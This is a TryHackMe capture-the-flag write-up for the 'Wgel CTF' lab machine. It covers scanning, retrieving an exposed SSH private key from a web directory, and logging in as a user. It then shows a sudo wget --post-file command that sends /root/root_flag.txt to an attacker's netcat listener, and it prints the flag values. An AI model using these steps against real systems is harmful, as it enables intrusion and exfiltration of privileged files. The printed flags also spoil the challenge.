# <div align="center">Wgel CTF - TryHackMe writeup</div>

<div align="center">Can you exfiltrate the root flag?</div>

<div align="center"> <img alt="Difficulty: Easy" src="https://img.shields.io/badge/Difficulty-Easy-brightgreen" /> <img alt="OS: Linux" src="https://img.shields.io/badge/OS-Linux-blue" /> </div>

<p align="center"><img src="images/01-banner.png" alt="Wgel CTF" width="300" /></p>

## Let start with Nmap scan to get info of running services.

```
nmap -sV -sC 10.10.79.31
```

<p align="center"><img src="images/02-nmap-scan.png" alt="Nmap scan" /></p>

OK so, There are two services running

- ssh on port 22.
- Http on port 80.

## Let's navigate to this website

<p align="center"><img src="images/03-apache-default-page.png" alt="Apache2 Ubuntu default page" /></p>

Its an apache2 default page, I had a suspect and inspect the website got a comment in front-end code.

<p align="center"><img src="images/04-source-comment.png" alt="Comment in the page source" /></p>

That reviles username **Jessie**. Nothings much

## Let make a Directory Scan

Let I'm using **dirsearch** because it much easy to use and I feel it little faster than other you can use anything u like.

```
dirsearch -u 10.10.79.31
```

<p align="center"><img src="images/05-dirsearch.png" alt="dirsearch results" /></p>

We got the hidden directory /sitemap

<p align="center"><img src="images/06-sitemap-site.png" alt="The /sitemap website" /></p>

Let make another directory scan on /sitemap

```
dirsearch -u 10.10.79.31/sitemap
```

<p align="center"><img src="images/07-dirsearch-sitemap.png" alt="dirsearch on /sitemap" /></p>

Here is an id_rsa key In **http://10.10.79.31/sitemap/.ssh/id_rsa**

Let copy the whole and past in a txt file

<p align="center"><img src="images/08-id-rsa.png" alt="The id_rsa key" /></p>

SO we Have RSA key and Username **Jessie** and ssh is open.

## Let try To login ssh with id_rsa

Before logged in let change permission of id_rsa

```
chmod 600 id_rsa
```

<p align="center"><img src="images/09-chmod.png" alt="chmod 600 id_rsa" /></p>

Let try to login

```
ssh jessie@10.10.79.31 -i id_rsa
```

<p align="center"><img src="images/10-ssh-login.png" alt="SSH login as jessie" /></p>

Awesome !! We logged in

## Let find User flag.txt

I just used find command to locate user-flag.txt

```
find / -type f -name user*.txt 2> /dev/null
```

<p align="center"><img src="images/11-find-user-flag.png" alt="Finding the user flag" /></p>

Let try to **cat**

```
cat /home/jessie/Documents/user_flag.txt
```

**User-flag.txt**

```
057c67131c3d5e42dd5cd3075b198ff6
```

<p align="center"><img src="images/12-user-flag.png" alt="User flag" /></p>

as we find the user flag let find root.

## Let's escalate privileges

let try if we can run any command as sudo.

```
sudo -l
```

<p align="center"><img src="images/13-sudo-l.png" alt="sudo -l output" /></p>

OK so we can use wget as sudo ,Let go to gtfobins.

<p align="center"><img src="images/14-gtfobins-search.png" alt="GTFOBins search for wget" /></p>

- https://gtfobins.github.io/gtfobins/wget/

<p align="center"><img src="images/15-gtfobins-sudo.png" alt="GTFOBins wget sudo" /></p>

My machine got expired I need to restart

my new IP = 10.10.210.247

So we can use sudo with wget to post or download any content of file, In order to gain root flag we need to specify the parameter --post-file and establish connection with netcat. So we can view content of root.txt file.

```
sudo /usr/bin/wget --post-file=<path of file> <Listening IP>
```

Open terminal

In Your system start netcat listener to gain connects. Default port 80

```
sudo nc -lnvp 80
```

<p align="center"><img src="images/16-netcat-listener.png" alt="Netcat listener on port 80" /></p>

In target terminal:

```
sudo /usr/bin/wget --post-file=/root/root_flag.txt "Your Ip"
```

<p align="center"><img src="images/17-wget-post-file.png" alt="wget --post-file" /></p>

The Connection wast established successfully.

In netcat we got the content of root_flag.txt

<p align="center"><img src="images/18-root-flag.png" alt="Root flag received in netcat" /></p>

Here is our root flag

**Root flag.txt**

```
b1b968b37519ad1daa6408188649263d
```

Thank you
